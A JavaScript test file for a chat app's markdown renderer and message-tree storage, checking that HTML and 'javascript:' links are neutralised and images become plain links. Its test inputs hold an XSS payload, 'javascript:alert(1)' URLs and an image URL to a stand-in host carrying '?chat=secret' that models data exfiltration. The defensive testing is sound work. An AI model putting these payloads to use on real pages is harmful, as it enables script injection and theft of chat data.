import test, { after, before } from 'node:test'
import assert from 'node:assert/strict'
import { fileURLToPath } from 'node:url'

import { createServer } from 'vite'

// These modules import through the "@" alias, which only Vite resolves.
let vite

before(async () => {
    vite = await createServer({
        root: fileURLToPath(new URL('..', import.meta.url)),
        server: { middlewareMode: true, hmr: false, ws: false },
        appType: 'custom',
        logLevel: 'error',
    })
})

after(() => vite.close())

test('link labels render inline markdown without letting HTML through', async () => {
    const { markdownToHtml } = await vite.ssrLoadModule('/src/utils/markdown.js')

    assert.match(markdownToHtml('[`a.js`](https://x.y "T")'), /title="T"[^>]*><code>a\.js<\/code><\/a>/)
    assert.doesNotMatch(markdownToHtml('[<img src=x onerror=y>](https://x.y)'), /<img/)
    assert.match(markdownToHtml('[x](javascript:alert(1))'), /href="#"/)
})

test('a picture in an answer is a link, so nothing is fetched by itself', async () => {
    const { markdownToHtml } = await vite.ssrLoadModule('/src/utils/markdown.js')
    const html = markdownToHtml('![a chart](https://evil.example/x.png?chat=secret) ![](javascript:alert(1))')

    assert.doesNotMatch(html, /<img/i)
    assert.match(html, /<a href="https:\/\/evil\.example[^>]*>a chart<\/a>/)
    assert.doesNotMatch(html, /href="javascript/)
})

test('failed turns and failed images survive a save and reload', async () => {
    const tree = await vite.ssrLoadModule('/src/composables/useMessageTree.js')

    tree.resetTree()
    tree.appendNode({ role: 'user', content: 'Hi' })
    tree.appendNode({ role: 'bot', content: 'Partial', citations: [{ idx: 1, title: 'T', url: 'https://x.y' }], errorText: 'Error: cut', retryWithoutThinking: true, failedModel: 'm' })
    tree.appendNode({ role: 'bot', content: '', errorText: 'Error: no', isImage: true, imageOp: 'generate', imagePrompt: 'cat' })

    const stored = JSON.parse(JSON.stringify(tree.serializeTree()))
    const [, answer, image] = tree.hydrateTree({ tree: stored })
    assert.deepEqual(answer.citations, [{ idx: 1, title: 'T', url: 'https://x.y' }])

    assert.equal(answer.content, 'Partial')
    assert.equal(answer.errorText, 'Error: cut')
    assert.equal(answer.retryWithoutThinking, true)
    assert.equal(answer.failedModel, 'm')
    assert.equal(answer.image, undefined)
    assert.deepEqual(image.image, { id: null, prompt: 'cat', op: 'generate' })
})
